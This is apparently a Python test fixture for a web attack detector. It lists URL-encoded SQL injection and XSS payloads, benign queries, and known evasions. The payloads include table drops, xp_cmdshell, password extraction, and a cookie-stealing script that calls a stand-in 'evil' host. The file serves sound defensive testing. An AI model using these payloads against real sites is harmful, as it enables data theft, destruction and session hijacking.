"""Hand-written payload corpus for tests. It is small and written by the same person who
wrote the rules, so it proves the rules do what they claim, NOT real-world accuracy.
Real accuracy is measured in slice 3 on public datasets."""

# Query-string values exactly as an attacker would send them (still URL-encoded).
SQLI_ATTACKS = [
    "%27%20OR%20%271%27%3D%271",  # ' OR '1'='1
    "%27+OR+1%3D1--",  # ' OR 1=1--
    "1%20OR%201%3D1",
    "admin%27--",
    "admin%27%20--%20",
    "%27%20or%20%27a%27%3D%27a",
    "%27or%271%27%3D%271",  # no spaces
    "%22%20or%20%22%22%3D%22",  # " or ""="
    "1%27%20UNION%20SELECT%201%2C2%2C3--",
    "1+UNION+ALL+SELECT+NULL,NULL,NULL",
    "1%27%2F%2A%2150000union%2A%2F%2F%2A%2150000select%2A%2F1",  # MySQL version comments
    "1%3BDROP%20TABLE%20users--",
    "1%3B%20DELETE%20FROM%20users",
    "x%27%3BINSERT%20INTO%20users%20VALUES%281%29",
    "1%20AND%20SLEEP%285%29",
    "1%27%20AND%20pg_sleep%2810%29--",
    "1%3BWAITFOR%20DELAY%20%270%3A0%3A5%27",
    "1%20AND%20BENCHMARK%281000000%2CMD5%281%29%29",
    "%27%20UNION%20SELECT%20name%20FROM%20sqlite_master--",
    "1%20UNION%20SELECT%20table_name%20FROM%20information_schema.tables",
    "%27%20AND%201%3D%28SELECT%20COUNT%28%2A%29%20FROM%20users%29--",
    "1%20AND%20EXTRACTVALUE%281%2CCONCAT%280x7e%2C%28SELECT%20user%28%29%29%29%29",
    "%2527%2520OR%2520%25271%2527%253D%25271",  # double URL-encoded
    "%EF%BC%87%20OR%20%EF%BC%91%3D%EF%BC%91",  # full-width quote and digit
    "1%27%20AND%20ASCII%28SUBSTRING%28%28SELECT%20password%20FROM%20users%29%2C1%2C1%29%29%3E64--",
    "1%20OR%202%3E1",  # numeric comparison tautology
    "1%20AND%20%28SELECT%20COUNT%28%2A%29%20FROM%20generate_series%281%2C5000000%29%29",
    "%27%3B%20EXEC%20xp_cmdshell%28%27dir%27%29--",
    "1%27%20into%20outfile%20%27%2Ftmp%2Fx%27--",
    "%27%0AOR%0A%271%27%3D%271",  # newlines as whitespace
]

XSS_ATTACKS = [
    "%3Cscript%3Ealert%281%29%3C%2Fscript%3E",
    "<script>alert(1)</script>",
    "<ScRiPt>alert(1)</sCrIpT>",
    "%253Cscript%253Ealert%25281%2529",  # double-encoded
    "%3Cimg%20src%3Dx%20onerror%3Dalert%281%29%3E",
    "%3Csvg%2Fonload%3Dalert%281%29%3E",
    "%3Cbody%20onload%3Dalert%281%29%3E",
    "%22%3E%3Cscript%3Ealert%281%29%3C%2Fscript%3E",
    "%22%20onmouseover%3D%22alert%281%29",
    "%27%20onfocus%3D%27alert%281%29%27%20autofocus%20x%3D%27",
    "javascript%3Aalert%281%29",
    "java%09script%3Aalert%281%29",  # tab inside the scheme
    "%26%23106%3Bavascript%3Aalert%281%29",  # &#106;avascript:
    "%3Ciframe%20src%3D%22javascript%3Aalert%281%29%22%3E",
    "%3Ciframe%20srcdoc%3D%22x%22%3E",
    "%3Cobject%20data%3D%22data%3Atext%2Fhtml%2C%3Cscript%3E%22%3E",
    "data%3Atext%2Fhtml%3Bbase64%2CPHNjcmlwdD4%3D",
    "%3Cscript%3Edocument.location%3D%27http%3A%2F%2Fevil%2F%3Fc%3D%27%2Bdocument.cookie%3C%2Fscript%3E",
    "%3Cimg%20src%3Dx%20onerror%3Deval%28atob%28%27YQ%3D%3D%27%29%29%3E",
    "%3Cdetails%20open%20ontoggle%3Dalert%281%29%3E",
    "%3Cmarquee%20onstart%3Dalert%281%29%3E",
    "%26lt%3Bscript%26gt%3Balert%281%29%26lt%3B%2Fscript%26gt%3B",  # entity-encoded
    "%EF%BC%9Cscript%EF%BC%9Ealert%281%29%EF%BC%9C%2Fscript%EF%BC%9E",  # full-width < >
    "%3Cscr%00ipt%3Ealert%281%29%3C%2Fscript%3E",  # NUL inside the tag name
    "%3Cmath%3E%3Cmtext%3E",
    "%3Cinput%20onfocus%3Dalert%281%29%20autofocus%3E",
    "%3Cscript%20src%3D%2F%2Fevil.example%2Fx.js%3E%3C%2Fscript%3E",
]

# Should be flagged (score 40 to 60) but not labeled as an attack.
FLAGGED_ONLY = [
    ("select%20one%20from%20the%20list", "SQLI-008"),  # looks like SQL, is plain English
    ("1%20order%20by%203--", "SQLI-011"),
    ("alert%281%29", "XSS-008"),
]

BENIGN = [
    "laptop",
    "wireless+headphones",
    "O%27Brien",
    "it%27s+a+nice+day",
    "Tom+%26+Jerry",
    "1+or+2+items",
    "red+or+blue",
    "price%3A+10-20",
    "50%25+off",
    "user%40example.com",
    "https%3A%2F%2Fexample.com%2Fpath%3Fa%3D1%26b%3D2",
    "2026-12-20",
    "hello+world%21",
    "my+name+is+Bob+and+I+like+select+items",
    "Please+update+my+address",
    "order+number+12345",
    "drop+me+a+line",
    "I+want+to+delete+my+account",
    "the+union+of+two+sets",
    "John+O%27Neil+%23ranked+1",
    "C%2B%2B+and+C%23",
    "a%3Db",
    "x+%3D+5",
    "%E4%BD%A0%E5%A5%BD",
    "caf%C3%A9",
    "100%25+cotton",
    "size%3AL%2Ccolor%3Ared",
    "email+me+at+bob%40mail.com",
    "what+is+JavaScript%3F",
    "JavaScript%3A+The+Good+Parts",
    "Alert+%28monitoring%29+settings",
    "on+sale+now",
    "select+a+size",
    "1%3D1",
    "rock+%26+roll",
    "set+a+reminder%3B+update+later",
    "Q%26A+session",
    "version+2.0.1",
    "path%2Fto%2Ffile.txt",
    "a-b-c+d_e",
    "SELECT",
]

# Evasions the signatures are known to miss. They are expected to be caught by the ML
# layers (slice 3+). Marked xfail so the gap stays visible instead of hidden.
KNOWN_EVASIONS = [
    ("1%20OR%20true", "boolean keyword tautology"),
    ("%27%20OR%20%27a%27%20%3E%20%27A", "string inequality tautology"),
    ("%27%7C%7C%28SELECT%20%27%27%29%7C%7C%27", "concatenation-based probe"),
    (
        "%3Cstyle%3E%40import%20url%28%2F%2Fevil.example%2Fx.css%29%3C%2Fstyle%3E",
        "CSS import injection",
    ),
    (
        "%22%3E%3Cmeta%20http-equiv%3Drefresh%20content%3D%220%3Burl%3D%2F%2Fevil.example%22%3E",
        "meta refresh redirect",
    ),
    (
        "%3Cform%20action%3D%22%2F%2Fevil.example%22%3E%3Cinput%20type%3Dsubmit%3E",
        "HTML form injection (phishing)",
    ),
]
